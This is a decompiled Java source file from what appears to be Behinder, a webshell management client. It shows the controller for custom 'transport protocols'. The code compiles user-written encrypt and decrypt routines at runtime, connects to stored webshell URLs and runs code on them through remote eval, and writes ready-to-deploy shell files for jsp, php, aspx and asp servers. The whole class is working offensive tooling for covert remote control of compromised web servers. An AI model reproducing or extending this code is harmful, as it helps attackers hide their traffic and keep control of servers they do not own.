/*
 * Decompiled with CFR 0.153-SNAPSHOT (d6f6758-dirty).
 * 
 * Could not load the following classes:
 *  netscape.javascript.JSObject
 */
package net.rebeyond.behinder.ui.controller;

import java.awt.Desktop;
import java.io.File;
import java.lang.reflect.Method;
import java.security.MessageDigest;
import java.util.Arrays;
import java.util.Base64;
import java.util.HashMap;
import java.util.List;
import java.util.Map;
import java.util.Optional;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import javafx.collections.FXCollections;
import javafx.fxml.FXML;
import javafx.scene.control.Button;
import javafx.scene.control.ButtonType;
import javafx.scene.control.ComboBox;
import javafx.scene.control.Hyperlink;
import javafx.scene.control.TextField;
import javafx.scene.control.Tooltip;
import javafx.scene.web.WebView;
import javafx.stage.FileChooser;
import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;
import net.rebeyond.behinder.core.Constants;
import net.rebeyond.behinder.core.Params;
import net.rebeyond.behinder.core.ShellService;
import net.rebeyond.behinder.dao.ShellManager;
import net.rebeyond.behinder.dao.TransProtocolDao;
import net.rebeyond.behinder.entity.AlreadyExistException;
import net.rebeyond.behinder.entity.TransProtocol;
import net.rebeyond.behinder.utils.Utils;
import netscape.javascript.JSObject;
import org.json.JSONArray;
import org.json.JSONObject;

public class TransProtocolPaneController {
    @FXML
    private WebView encodeWebview;
    @FXML
    private WebView decodeWebview;
    @FXML
    private WebView encodeWebviewRemote;
    @FXML
    private WebView decodeWebviewRemote;
    @FXML
    private ComboBox scriptTypeCombo;
    @FXML
    private ComboBox transProtocolCombo;
    @FXML
    private ComboBox shellCombo;
    @FXML
    private Button saveBtn;
    @FXML
    private Button cancelBtn;
    @FXML
    private Button encodeBtn;
    @FXML
    private Button decodeBtn;
    @FXML
    private Button encodeRemoteBtn;
    @FXML
    private Button decodeRemoteBtn;
    @FXML
    private Hyperlink refreshLink;
    @FXML
    private Hyperlink createLink;
    @FXML
    private Hyperlink deleteLink;
    @FXML
    private Hyperlink exportLink;
    @FXML
    private Hyperlink importLink;
    @FXML
    private Hyperlink resetLink;
    @FXML
    private Hyperlink makeServerLink;
    @FXML
    private TextField clearTxt;
    @FXML
    private TextField decryptTxt;
    @FXML
    private TextField encryptTxt;
    @FXML
    private TextField clearRemoteTxt;
    @FXML
    private TextField decryptRemoteTxt;
    @FXML
    private TextField encryptRemoteTxt;
    private String currentName;
    private String currentType = "jsp";
    private String key = "rebeyond";
    private String EncryptName = "Encrypt";
    private String DecryptName = "Decrypt";
    private JSONObject currentShell;
    private TransProtocolDao transProtocolDao = new TransProtocolDao();
    private ShellManager shellManager;
    private static Map<String, String[]> fileExtMap = new HashMap<String, String[]>();

    public void init() {
        try {
            this.shellManager = new ShellManager();
            this.initWebview();
            this.initScriptTypeCombo();
            this.initTransProtocolCombo();
            this.initBtns();
        } catch (Exception e) {
            e.printStackTrace();
            Utils.showErrorMessage("\u9519\u8bef", "\u4f20\u8f93\u534f\u8bae\u7a97\u53e3\u521d\u59cb\u5316\u5931\u8d25\n" + e.getMessage());
        }
    }

    private void initBtns() {
        this.saveBtn.setOnAction(event -> {
            if (this.verify()) {
                try {
                    if (this.currentName.trim().equals("")) {
                        throw new Exception("\u4f20\u8f93\u534f\u8bae\u540d\u79f0\u4e0d\u80fd\u4e3a\u7a7a\u3002");
                    }
                    if (this.currentName.equals("default")) {
                        throw new Exception("\u9ed8\u8ba4\u4f20\u8f93\u534f\u8bae\u4e0d\u652f\u6301\u4fee\u6539\u3002\u8bf7\u521b\u5efa\u65b0\u540d\u79f0\u3002");
                    }
                    TransProtocol transProtocolLocal = new TransProtocol();
                    transProtocolLocal.setName(this.currentName);
                    transProtocolLocal.setType("jsp");
                    String localEncode = this.getCode(this.encodeWebview);
                    String localDecode = this.getCode(this.decodeWebview);
                    transProtocolLocal.setEncode(localEncode);
                    transProtocolLocal.setDecode(localDecode);
                    try {
                        this.transProtocolDao.addEntity(transProtocolLocal);
                    } catch (AlreadyExistException e) {
                        this.transProtocolDao.updateTransProtocol(this.currentName, "jsp", localEncode, localDecode);
                        Params.payloadClassCache.remove(this.currentName);
                    }
                    if (!this.currentType.equals("jsp")) {
                        TransProtocol transProtocolRemote = new TransProtocol();
                        transProtocolRemote.setName(this.currentName);
                        transProtocolRemote.setType(this.currentType);
                        String remoteEncode = this.getCode(this.encodeWebviewRemote);
                        String remoteDecode = this.getCode(this.decodeWebviewRemote);
                        transProtocolRemote.setEncode(remoteEncode);
                        transProtocolRemote.setDecode(remoteDecode);
                        try {
                            this.transProtocolDao.addEntity(transProtocolRemote);
                        } catch (AlreadyExistException e) {
                            this.transProtocolDao.updateTransProtocol(this.currentName, this.currentType, remoteEncode, remoteDecode);
                        }
                    }
                    Utils.showInfoMessage("\u6210\u529f", "\u4fdd\u5b58\u6210\u529f");
                } catch (Exception e) {
                    Utils.showErrorMessage("\u5931\u8d25", e.getMessage());
                }
            }
        });
        this.cancelBtn.setOnAction(event -> {});
        this.encodeBtn.setOnAction(event -> {
            String clearContent = this.clearTxt.getText();
            try {
                byte[] encryptContent = this.encode(clearContent.getBytes());
                this.encryptTxt.setText(new String(encryptContent));
                this.encryptTxt.setUserData(encryptContent);
                this.encryptTxt.setTooltip(new Tooltip(Base64.getEncoder().encodeToString(encryptContent)));
            } catch (Exception e) {
                e.printStackTrace();
                Utils.showErrorMessage("\u63d0\u793a", "\u52a0\u5bc6\u5931\u8d25\uff0c\u8bf7\u68c0\u67e5\u52a0\u5bc6\u51fd\u6570:\n" + e.getMessage());
            }
        });
        this.encryptTxt.textProperty().addListener((observable2, oldValue, newValue) -> {
            this.encryptTxt.setUserData(newValue.getBytes());
            this.encryptTxt.setTooltip(new Tooltip(Base64.getEncoder().encodeToString(newValue.getBytes())));
        });
        this.decodeBtn.setOnAction(event -> {
            byte[] encryptContent = (byte[])this.encryptTxt.getUserData();
            try {
                byte[] decryptContent = this.decode(encryptContent);
                this.decryptTxt.setText(new String(decryptContent));
            } catch (Exception e) {
                Utils.showErrorMessage("\u63d0\u793a", "\u89e3\u5bc6\u5931\u8d25\uff0c\u8bf7\u68c0\u67e5\u89e3\u5bc6\u51fd\u6570\u3002");
                e.printStackTrace();
            }
        });
        this.encodeRemoteBtn.setOnAction(event -> {
            String encodeRemoteSource = this.getCode(this.encodeWebviewRemote);
            String clearContent = this.clearRemoteTxt.getText();
            try {
                String newDecryptName;
                String evalCode;
                ShellService shellService = new ShellService(this.currentShell);
                shellService.doConnect();
                String code = "";
                if (this.currentType.equals("jsp")) {
                    evalCode = Constants.JAVA_EVAL_CODE_ENCRYPT_TEMPLATE;
                    newDecryptName = Utils.getRandomAlpha(6);
                    encodeRemoteSource = encodeRemoteSource.replaceFirst("Encrypt", newDecryptName);
                    code = String.format(evalCode, newDecryptName, clearContent, encodeRemoteSource);
                } else if (this.currentType.equals("aspx")) {
                    evalCode = Constants.ASPX_EVAL_CODE_ENCRYPT_TEMPLATE;
                    newDecryptName = Utils.getRandomAlpha(6);
                    encodeRemoteSource = encodeRemoteSource.replaceFirst("Encrypt", newDecryptName);
                    code = String.format(evalCode, newDecryptName, clearContent, encodeRemoteSource);
                } else if (this.currentType.equals("php")) {
                    evalCode = Constants.PHP_EVAL_CODE_ENCRYPT_TEMPLATE;
                    newDecryptName = Utils.getRandomAlpha(6);
                    encodeRemoteSource = encodeRemoteSource.replaceFirst("Encrypt", newDecryptName);
                    code = String.format(evalCode, newDecryptName, clearContent, encodeRemoteSource);
                } else if (this.currentType.equals("asp")) {
                    evalCode = Constants.ASP_EVAL_CODE_ENCRYPT_TEMPLATE;
                    newDecryptName = Utils.getRandomAlpha(6);
                    encodeRemoteSource = encodeRemoteSource.replace("Encrypt", newDecryptName);
                    code = String.format(evalCode, newDecryptName, clearContent, encodeRemoteSource);
                }
                String encryptContent = shellService.eval(code);
                if (this.currentType.equals("asp")) {
                    StringBuilder sb = new StringBuilder(encryptContent.length());
                    for (int i = 0; i < encryptContent.length(); ++i) {
                        char ch = encryptContent.charAt(i);
                        if (ch > '\u00ff') continue;
                        sb.append(ch);
                    }
                    byte[] ascii = sb.toString().getBytes("ISO-8859-1");
                    encryptContent = new String(ascii);
                }
                byte[] encryptBytes = Base64.getDecoder().decode(encryptContent);
                this.encryptRemoteTxt.setText(new String(encryptBytes));
                this.encryptRemoteTxt.setUserData(encryptBytes);
            } catch (Exception e) {
                e.printStackTrace();
                Utils.showErrorMessage("\u9519\u8bef", "\u9a8c\u8bc1Shell\u8fde\u63a5\u5931\u8d25");
            }
        });
        this.decodeRemoteBtn.setOnAction(event -> {
            String decodeRemoteSource = this.getCode(this.decodeWebviewRemote);
            String encryptContent = Base64.getEncoder().encodeToString((byte[])this.encryptRemoteTxt.getUserData());
            try {
                String newDecryptName;
                ShellService shellService = new ShellService(this.currentShell);
                shellService.doConnect();
                String evalCode = Constants.JAVA_EVAL_CODE_DECRYPT_TEMPLATE;
                String code = "";
                if (this.currentType.equals("jsp")) {
                    evalCode = Constants.JAVA_EVAL_CODE_DECRYPT_TEMPLATE;
                    newDecryptName = Utils.getRandomAlpha(6);
                    decodeRemoteSource = decodeRemoteSource.replaceFirst("Decrypt", newDecryptName);
                    code = String.format(evalCode, newDecryptName, encryptContent, decodeRemoteSource);
                } else if (this.currentType.equals("aspx")) {
                    evalCode = Constants.ASPX_EVAL_CODE_DECRYPT_TEMPLATE;
                    newDecryptName = Utils.getRandomAlpha(6);
                    decodeRemoteSource = decodeRemoteSource.replaceFirst("Decrypt", newDecryptName);
                    code = String.format(evalCode, newDecryptName, encryptContent, decodeRemoteSource);
                } else if (this.currentType.equals("php")) {
                    evalCode = Constants.PHP_EVAL_CODE_DECRYPT_TEMPLATE;
                    newDecryptName = Utils.getRandomAlpha(6);
                    decodeRemoteSource = decodeRemoteSource.replaceFirst("Decrypt", newDecryptName);
                    code = String.format(evalCode, newDecryptName, encryptContent, decodeRemoteSource);
                } else if (this.currentType.equals("asp")) {
                    evalCode = Constants.ASP_EVAL_CODE_DECRYPT_TEMPLATE;
                    newDecryptName = Utils.getRandomAlpha(6);
                    decodeRemoteSource = decodeRemoteSource.replace("Decrypt", newDecryptName);
                    code = String.format(evalCode, newDecryptName, encryptContent, decodeRemoteSource);
                }
                String decryptContent = shellService.eval(code);
                if (this.currentType.equals("asp")) {
                    StringBuilder sb = new StringBuilder(decryptContent.length());
                    for (int i = 0; i < decryptContent.length(); ++i) {
                        char ch = decryptContent.charAt(i);
                        if (ch > '\u00ff') continue;
                        sb.append(ch);
                    }
                    byte[] ascii = sb.toString().getBytes("ISO-8859-1");
                    decryptContent = new String(ascii);
                }
                this.decryptRemoteTxt.setText(decryptContent);
            } catch (Exception e) {
                e.printStackTrace();
                Utils.showErrorMessage("\u9519\u8bef", "\u9a8c\u8bc1Shell\u8fde\u63a5\u5931\u8d25");
            }
        });
        this.refreshLink.setOnMouseClicked(event -> {
            try {
                this.initTransProtocolCombo();
            } catch (Exception e) {
                Utils.showErrorMessage("\u9519\u8bef", "\u5237\u65b0\u5931\u8d25");
            }
        });
        this.createLink.setOnMouseClicked(event -> {
            String name = Utils.showInputBox("\u8f93\u5165", "\u8bf7\u8f93\u5165\u9700\u8981\u521b\u5efa\u7684\u534f\u8bae\u540d\u79f0", "\u534f\u8bae\u540d\u79f0", "");
            if (name == null) {
                return;
            }
            if (name.trim().equals("")) {
                Utils.showErrorMessage("\u9519\u8bef", "\u4f20\u8f93\u534f\u8bae\u540d\u79f0\u4e0d\u80fd\u4e3a\u7a7a");
                return;
            }
            TransProtocol transProtocolLocal = new TransProtocol();
            transProtocolLocal.setName(name);
            transProtocolLocal.setType("jsp");
            transProtocolLocal.setEncode("");
            transProtocolLocal.setDecode("");
            try {
                this.transProtocolDao.addEntity(transProtocolLocal);
                this.initTransProtocolCombo();
                this.transProtocolCombo.getSelectionModel().select(this.transProtocolCombo.getItems().stream().filter(e -> e.toString().equals(name)).findFirst().get());
            } catch (AlreadyExistException e2) {
                Utils.showErrorMessage("\u9519\u8bef", "\u8be5\u540d\u79f0\u5df2\u5b58\u5728");
            } catch (Exception e3) {
                Utils.showErrorMessage("\u9519\u8bef", "\u6dfb\u52a0\u5931\u8d25:" + e3.getMessage());
            }
        });
        this.deleteLink.setOnMouseClicked(event -> {
            if (this.currentName == null || this.currentName.equals("")) {
                Utils.showErrorMessage("\u63d0\u793a", "\u8bf7\u5148\u9009\u62e9\u9700\u8981\u5220\u9664\u7684\u901a\u4fe1\u534f\u8bae");
                return;
            }
            Optional<ButtonType> confirm = Utils.showConfirmMessage("\u786e\u8ba4", String.format("\u662f\u5426\u786e\u8ba4\u5220\u9664\u3010%s\u3011?", this.currentName));
            if (confirm.get() == ButtonType.OK) {
                try {
                    this.transProtocolDao.deleteByName(this.currentName);
                    this.initTransProtocolCombo();
                } catch (Exception e) {
                    Utils.showErrorMessage("\u9519\u8bef", "\u5220\u9664\u5931\u8d25" + e.getMessage());
                }
            }
        });
        this.exportLink.setOnMouseClicked(event -> {
            if (this.currentName == null || this.currentName.equals("")) {
                Utils.showErrorMessage("\u63d0\u793a", "\u8bf7\u5148\u9009\u62e9\u9700\u8981\u5bfc\u51fa\u7684\u901a\u4fe1\u534f\u8bae");
                return;
            }
            try {
                List<TransProtocol> transProtocolList = this.transProtocolDao.findTransProtocolsByName(this.currentName);
                String transProtocolConfig = JSONObject.valueToString(transProtocolList);
                FileChooser fileChooser = new FileChooser();
                fileChooser.setTitle("\u8bf7\u9009\u62e9\u4fdd\u5b58\u8def\u5f84");
                fileChooser.setInitialFileName(this.currentName + ".config");
                File selectedFile = fileChooser.showSaveDialog(this.exportLink.getScene().getWindow());
                if (selectedFile == null) {
                    return;
                }
                String localFilePath = selectedFile.getAbsolutePath();
                Utils.writeFileData(localFilePath, transProtocolConfig.getBytes());
                Utils.showInfoMessage("\u63d0\u793a", "\u5df2\u6210\u529f\u4fdd\u5b58\u81f3" + localFilePath);
            } catch (Exception e) {
                e.printStackTrace();
            }
        });
        this.importLink.setOnMouseClicked(event -> {
            try {
                FileChooser fileChooser = new FileChooser();
                fileChooser.setTitle("\u8bf7\u9009\u62e9\u9700\u8981\u4e0a\u4f20\u7684\u6587\u4ef6");
                File selectdFile = fileChooser.showOpenDialog(this.exportLink.getScene().getWindow());
                if (selectdFile == null) {
                    return;
                }
                String localFilePath = selectdFile.getAbsolutePath();
                byte[] fileContent = Utils.getFileData(localFilePath);
                String transProtocolConfig = new String(fileContent);
                JSONArray transProtocols = new JSONArray(transProtocolConfig);
                for (int i = 0; i < transProtocols.length(); ++i) {
                    TransProtocol transProtocol = (TransProtocol)Utils.json2Obj(transProtocols.getJSONObject(i), TransProtocol.class);
                    String name = transProtocol.getName();
                    String type = transProtocol.getType();
                    String encode = transProtocol.getEncode();
                    String decode = transProtocol.getDecode();
                    try {
                        this.transProtocolDao.addEntity(transProtocol);
                    } catch (AlreadyExistException e) {
                        Optional<ButtonType> buttonType = Utils.showConfirmMessage("\u786e\u8ba4", "\u5b58\u5728\u540c\u540d\u914d\u7f6e\uff0c\u662f\u5426\u786e\u8ba4\u8986\u76d6\u5982\u4e0b\u914d\u7f6e\uff1f\n" + String.format("\u4f20\u8f93\u534f\u8bae\u540d\u79f0\uff1a%s\uff0c\u7c7b\u578b\uff1a%s", name, type));
                        if (buttonType.get() != ButtonType.OK) continue;
                        this.transProtocolDao.updateTransProtocol(name, type, encode, decode);
                    }
                    Utils.showInfoMessage("\u63d0\u793a", String.format("\u5bfc\u5165\u6210\u529f\uff0c\u4f20\u8f93\u534f\u8bae\u540d\u79f0\uff1a%s\uff0c\u7c7b\u578b\uff1a%s", name, type));
                }
                this.initTransProtocolCombo();
            } catch (Exception e) {
                Utils.showErrorMessage("\u9519\u8bef", "\u5bfc\u5165\u5931\u8d25\n" + e.getMessage());
                e.printStackTrace();
            }
        });
        this.resetLink.setOnMouseClicked(event -> {
            Optional<ButtonType> buttonType = Utils.showConfirmMessage("\u786e\u8ba4", "\u786e\u8ba4\u5c06\u7cfb\u7edf\u5185\u7f6e\u4f20\u8f93\u534f\u8bae\uff08\u4e0d\u5305\u542b\u81ea\u5b9a\u4e49\u534f\u8bae\uff09\u6062\u590d\u81f3\u521d\u59cb\u72b6\u6001\uff1f");
            if (buttonType.get() == ButtonType.OK) {
                String[] defaultNames;
                for (String transName : defaultNames = new String[]{"aes", "xor", "xor_base64", "image", "json"}) {
                    try {
                        String transProtocolConfig = new String(Utils.getResourceData("net/rebeyond/behinder/resource/transprotocol/default_" + transName + ".config"));
                        JSONArray transProtocols = new JSONArray(transProtocolConfig);
                        for (int i = 0; i < transProtocols.length(); ++i) {
                            TransProtocol transProtocol = (TransProtocol)Utils.json2Obj(transProtocols.getJSONObject(i), TransProtocol.class);
                            String name = transProtocol.getName();
                            String type = transProtocol.getType();
                            String encode = transProtocol.getEncode();
                            String decode = transProtocol.getDecode();
                            try {
                                this.transProtocolDao.addEntity(transProtocol);
                                continue;
                            } catch (AlreadyExistException e) {
                                this.transProtocolDao.updateTransProtocol(name, type, encode, decode);
                            }
                        }
                    } catch (Exception e) {
                        e.printStackTrace();
                    }
                }
                Utils.showInfoMessage("\u63d0\u793a", String.format("\u91cd\u7f6e\u5b8c\u6210", new Object[0]));
                try {
                    this.initTransProtocolCombo();
                } catch (Exception e) {
                    e.printStackTrace();
                }
            }
        });
        this.makeServerLink.setOnMouseClicked(event -> {
            if (this.currentName == null || this.currentName.equals("")) {
                Utils.showErrorMessage("\u63d0\u793a", "\u8bf7\u5148\u9009\u62e9\u9700\u8981\u751f\u6210\u670d\u52a1\u7aef\u7684\u901a\u4fe1\u534f\u8bae");
                return;
            }
            try {
                List<TransProtocol> transProtocolList = this.transProtocolDao.findTransProtocolsByName(this.currentName);
                String serverDirStr = Utils.getSelfPath("UTF-8") + File.separator + "server" + File.separator + this.currentName;
                File serverDir = new File(serverDirStr);
                if (serverDir.exists() && !serverDir.isDirectory()) {
                    serverDir.delete();
                }
                serverDir.mkdirs();
                for (TransProtocol transProtocol : transProtocolList) {
                    String[] fileExtArr;
                    String type = transProtocol.getType();
                    for (String fileExt : fileExtArr = fileExtMap.get(type)) {
                        String shellFileName = "shell." + fileExt;
                        String templateBody = new String(Utils.getResourceData("net/rebeyond/behinder/resource/server/" + shellFileName));
                        templateBody = type.equals("aspx") ? String.format(templateBody, transProtocol.getDecode() + "\n" + transProtocol.getEncode(), this.DecryptName) : String.format(templateBody, transProtocol.getDecode(), this.DecryptName);
                        String shellFilePath = serverDirStr + File.separator + shellFileName;
                        Utils.writeFileData(shellFilePath, templateBody.getBytes());
                    }
                }
                Utils.showInfoMessage("\u63d0\u793a", "\u670d\u52a1\u7aef\u751f\u6210\u5b8c\u6210\u3002");
                Desktop.getDesktop().open(new File(serverDirStr));
            } catch (Exception e) {
                e.printStackTrace();
            }
        });
    }

    private void extractPadding(String shellBody) {
        Pattern pattern = Pattern.compile("<%[\\s\\S]*?%>");
        Matcher matcher = pattern.matcher(shellBody);
        shellBody = shellBody.replaceAll("<%[\\s\\S]*?%>", "");
    }

    private boolean verify() {
        try {
            byte[] clearContent = Utils.getRandomString(20).getBytes();
            byte[] encryptContent = this.encode(clearContent);
            byte[] decryptContent = this.decode(encryptContent);
            if (Arrays.equals(clearContent, decryptContent)) {
                return true;
            }
        } catch (Exception e) {
            Optional<ButtonType> buttonType = Utils.showConfirmMessage("\u786e\u8ba4", "\u4f20\u8f93\u534f\u8bae\u52a0\u89e3\u5bc6\u4e00\u81f4\u6027\u6821\u9a8c\u672a\u901a\u8fc7\uff0c\u662f\u5426\u4ecd\u7136\u4fdd\u5b58\uff1f");
            return buttonType.get() == ButtonType.OK;
        }
        return true;
    }

    private byte[] Encrypt(byte[] data, String key) throws Exception {
        MessageDigest md5 = MessageDigest.getInstance("MD5");
        md5.update(key.getBytes());
        byte[] byteArray = md5.digest();
        StringBuilder sb = new StringBuilder();
        for (byte b : byteArray) {
            sb.append(String.format("%02x", b));
        }
        key = sb.toString().substring(0, 16);
        byte[] raw = key.getBytes("utf-8");
        SecretKeySpec skeySpec = new SecretKeySpec(raw, "AES");
        Cipher cipher = Cipher.getInstance("AES/ECB/PKCS5Padding");
        cipher.init(1, skeySpec);
        byte[] encrypted = cipher.doFinal(data);
        return encrypted;
    }

    private byte[] encode(byte[] clearContent) throws Exception {
        String sourceCode = String.format(Constants.JAVA_CODE_TEMPLATE_SHORT, this.getCode(this.encodeWebview));
        byte[] payload = Utils.getClassFromSourceCode(sourceCode);
        Class encodeCls = new U(this.getClass().getClassLoader()).g(payload);
        Method encodeMethod = encodeCls.getDeclaredMethod("Encrypt", byte[].class);
        encodeMethod.setAccessible(true);
        byte[] result = (byte[])encodeMethod.invoke(encodeCls.newInstance(), new Object[]{clearContent});
        return result;
    }

    private byte[] decode(byte[] encryptContent) throws Exception {
        String sourceCode = String.format(Constants.JAVA_CODE_TEMPLATE_SHORT, this.getCode(this.decodeWebview));
        byte[] payload = Utils.getClassFromSourceCode(sourceCode);
        Class encodeCls = new U(this.getClass().getClassLoader()).g(payload);
        Method encodeMethod = encodeCls.getDeclaredMethod("Decrypt", byte[].class);
        encodeMethod.setAccessible(true);
        byte[] result = (byte[])encodeMethod.invoke(encodeCls.newInstance(), new Object[]{encryptContent});
        return result;
    }

    private void initScriptTypeCombo() {
        this.scriptTypeCombo.setItems(FXCollections.observableArrayList("jsp", "php", "aspx", "asp"));
        this.scriptTypeCombo.getSelectionModel().selectedItemProperty().addListener((options, oldValue, newValue) -> {
            this.currentType = newValue.toString();
            try {
                this.loadRemoteProtocol();
                this.loadShellCombo();
            } catch (Exception e) {
                e.printStackTrace();
            }
        });
        this.scriptTypeCombo.getSelectionModel().select(0);
    }

    private void initTransProtocolCombo() throws Exception {
        this.transProtocolCombo.getItems().clear();
        List<TransProtocol> transProtocolList = this.transProtocolDao.findTransProtocolByType(this.currentType);
        for (TransProtocol transProtocol : transProtocolList) {
            this.transProtocolCombo.getItems().add(transProtocol.getName());
        }
        this.transProtocolCombo.getSelectionModel().selectedItemProperty().addListener((options, oldValue, newValue) -> {
            this.currentName = newValue == null ? "" : newValue.toString();
            this.loadLocalProtocol();
            this.loadRemoteProtocol();
        });
    }

    private void loadShellCombo() throws Exception {
        this.shellCombo.getItems().clear();
        JSONArray shellList = this.shellManager.findShellByType(this.currentType);
        if (shellList.length() == 0) {
            return;
        }
        for (int i = 0; i < shellList.length(); ++i) {
            this.shellCombo.getItems().add(shellList.getJSONObject(i).getString("url"));
        }
        this.shellCombo.getSelectionModel().selectedItemProperty().addListener((options, oldValue, newValue) -> {
            if (newValue == null) {
                return;
            }
            try {
                this.currentShell = this.shellManager.getShellByUrl(newValue.toString()).getJSONObject(0);
            } catch (Exception e) {
                e.printStackTrace();
            }
        });
        this.shellCombo.getSelectionModel().select(0);
    }

    private void loadLocalProtocol() {
        try {
            TransProtocol transProtocol = this.transProtocolDao.findTransProtocolByNameAndType(this.currentName, "jsp");
            if (transProtocol != null) {
                this.setCode(this.encodeWebview, transProtocol.getEncode());
                this.setCode(this.decodeWebview, transProtocol.getDecode());
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    private void setCode(WebView webView, String value) {
        if (value == null) {
            value = "";
        }
        try {
            JSObject editor = (JSObject)webView.getEngine().executeScript("window.editor");
            editor.call("setValue", new Object[]{value});
        } catch (Exception exception) {
            // empty catch block
        }
    }

    private String getCode(WebView webView) {
        JSObject editor = (JSObject)webView.getEngine().executeScript("window.editor");
        return editor.call("getValue", new Object[0]).toString();
    }

    private void loadRemoteProtocol() {
        try {
            TransProtocol transProtocol = this.transProtocolDao.findTransProtocolByNameAndType(this.currentName, this.currentType);
            if (transProtocol != null) {
                this.setCode(this.encodeWebviewRemote, transProtocol.getEncode());
                this.setCode(this.decodeWebviewRemote, transProtocol.getDecode());
            } else {
                this.setCode(this.encodeWebviewRemote, "");
                this.setCode(this.decodeWebviewRemote, "");
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    private void initWebview() {
        this.encodeWebview.getEngine().load(this.getClass().getResource("/net/rebeyond/behinder/resource/codeEditor/editor_jsp.html").toExternalForm());
        this.decodeWebview.getEngine().load(this.getClass().getResource("/net/rebeyond/behinder/resource/codeEditor/editor_jsp.html").toExternalForm());
        this.encodeWebviewRemote.getEngine().load(this.getClass().getResource("/net/rebeyond/behinder/resource/codeEditor/editor_" + this.currentType + ".html").toExternalForm());
        this.decodeWebviewRemote.getEngine().load(this.getClass().getResource("/net/rebeyond/behinder/resource/codeEditor/editor_" + this.currentType + ".html").toExternalForm());
    }

    static {
        fileExtMap.put("jsp", new String[]{"jsp"});
        fileExtMap.put("aspx", new String[]{"aspx", "ashx"});
        fileExtMap.put("php", new String[]{"php"});
        fileExtMap.put("asp", new String[]{"asp"});
    }

    static class U
    extends ClassLoader {
        U(ClassLoader c) {
            super(c);
        }

        public Class g(byte[] b) {
            return super.defineClass(b, 0, b.length);
        }
    }
}

